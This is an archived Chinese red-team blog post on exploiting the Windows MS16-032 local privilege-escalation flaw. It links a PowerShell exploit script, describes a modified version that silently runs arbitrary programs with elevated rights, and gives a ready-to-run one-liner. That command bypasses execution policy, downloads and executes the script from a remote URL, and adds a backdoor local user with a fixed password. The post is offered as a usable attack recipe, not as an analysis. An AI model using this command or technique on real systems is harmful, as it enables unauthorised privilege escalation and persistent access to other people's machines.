---
title: MS16-032 windows本地提权
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/MS16-032-Windows-Privilege-Escalation.html
published_at: '2016-04-22'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- 提权
summary: exploit-db的详情：https://www.exploit-db.com/exploits/39574/ 试用系统：Tested on x32 Win7, x64 Win8, x64 2k12R2 提权powershell脚本：
  Invoke-MS16-032.ps1 测试详情：
license: 版权归原作者所有
content_hash: sha256:311fbe90dc49d450e049d3ca099d961acf0681cef1fbaf930d8a64eaab4a3438
---

> **原文标题**：MS16-032 windows本地提权
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/MS16-032-Windows-Privilege-Escalation.html>
> **发布日期**：2016-04-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

exploit-db的详情：
<https://www.exploit-db.com/exploits/39574/>

试用系统：
Tested on x32 Win7, x64 Win8, x64 2k12R2

提权powershell脚本：

[Invoke-MS16-032.ps1](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Invoke-MS16-032.ps1)

测试详情：

![Privilege.gif](./images/01.gif)

为了方便使用，对这个脚本进行了简单的修改，可以执行任意程序，并可以添加参数执行（全程无弹框）脚本地址为：
[Invoke-MS16-032.ps1](https://raw.githubusercontent.com/Ridter/Pentest/master/powershell/MyShell/Invoke-MS16-032.ps1)

使用方式如下:
添加用户：

![demo.gif](./images/02.gif)

运行某程序：

![app.gif](./images/03.gif)

远程加用户：
直接执行如下命令，可进行提权并添加用户：

```armasm
powershell -nop -exec bypass -c "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/Ridter/Pentest/master/powershell/MyShell/Invoke-MS16-032.ps1');Invoke-MS16-032 -Application cmd.exe -commandline '/c net user evi1cg test123 /add'"
```

演示如下：

![remote.gif](./images/04.gif)
